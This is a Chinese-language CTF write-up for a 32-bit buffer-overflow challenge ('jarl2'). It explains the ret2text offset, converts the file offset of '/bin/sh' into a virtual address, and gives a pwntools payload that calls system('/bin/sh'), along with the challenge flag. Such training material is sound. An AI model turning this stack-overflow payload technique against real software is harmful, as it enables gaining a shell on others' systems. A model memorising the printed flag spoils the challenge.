# 10 jarl2

> flag：`CTF2{2dd1d445-563a-4038-b704-f846bb038242}`

## 考点
**32 位 ret2text，后门是 `system`，`/bin/sh` 藏在 `.data` 的全局变量里（没有名字可查）。**

## 题目信息
```
Arch:    i386-32-little
RELRO:   Partial RELRO
Stack:   No canary found
NX:      NX enabled
PIE:     No PIE (0x8048000)
```

## 偏移
```asm
0804844b <vulnerable_function>:
 804844c: push %ebp
 804844e: sub  $0x88,%esp      ← 栈帧 0x88
 804846c: lea  -0x88(%ebp),%eax ← buf = ebp-0x88
 8048475: call read@plt
 804847e: leave
 804847f: ret
```
**偏移 = 0x88 + 4 = 136 + 4 = 140**（32 位 `saved ebp` 是 4 字节，不是 8）。

## 卡在哪
**找不到 `/bin/sh` 的地址。**

`nm` 里没有 `shell` / `sh` 这种名字，只有一个 `0804a024 D hint`。

## 怎么想通
### 两条独立路径互证
**路 1（符号）**
```bash
nm jarl2 | grep -iE " [DdBb] "     # D=已初始化数据, B=.bss
0804a024 D hint
```

**路 2（字符串 + 段表换算）**
```bash
strings -t x jarl2 | grep "/bin/sh"
1024 /bin/sh                       ← 1024 是十六进制 0x1024，是【文件偏移】不是地址

readelf -S jarl2 | grep -A1 ".data"
.data  PROGBITS  0804a01c  00101c  ← 段虚拟地址 0x804a01c，段文件偏移 0x101c
```

**换算公式**
```
虚拟地址 = 段虚拟地址 + (文件偏移 − 段文件偏移)
         = 0x0804a01c + (0x1024 − 0x101c)
         = 0x0804a024   ✅
```

### 为什么不能直接 `+0x8048000`
| 段 | 文件偏移 | 虚拟地址 | 差值 |
|---|---|---|---|
| `.rodata` | 0x538 | 0x8048538 | +0x8048000 |
| `.data` | 0x101c | 0x804a01c | **+0x8049000** |

**每个 LOAD 段各自按页对齐，基址不同。必须查段表，不能猜。**

### `objdump` 找不到它
```bash
objdump -d jarl2 | grep 804a024    # 输出为空
```
**`hint` 是没有任何代码引用的全局变量 —— 出题人故意放的。**

## payload
```python
payload  = b"A" * 140
payload += p32(0x08048320)   # system
payload += p32(0x0804a024)   # "/bin/sh"
```

**严格说应该写成三段**（32 位 cdecl：`[esp]` 是返回地址，`[esp+4]` 才是第 1 个参数）：

```python
payload += p32(0x08048320) + p32(0) + p32(0x0804a024)
```

两段式能通，是因为 `system` 抢到的那格「返回地址」正好残留着一个合法值 —— **能通是运气，不是对。**
这和 08 `same` 里垫 `p32(exit)` 是同一个道理。

## 一句话记法
> **`strings -t x` 给的是文件偏移，不是地址。**
> **换算只有一个公式：段虚拟地址 + (偏移 − 段文件偏移)。**
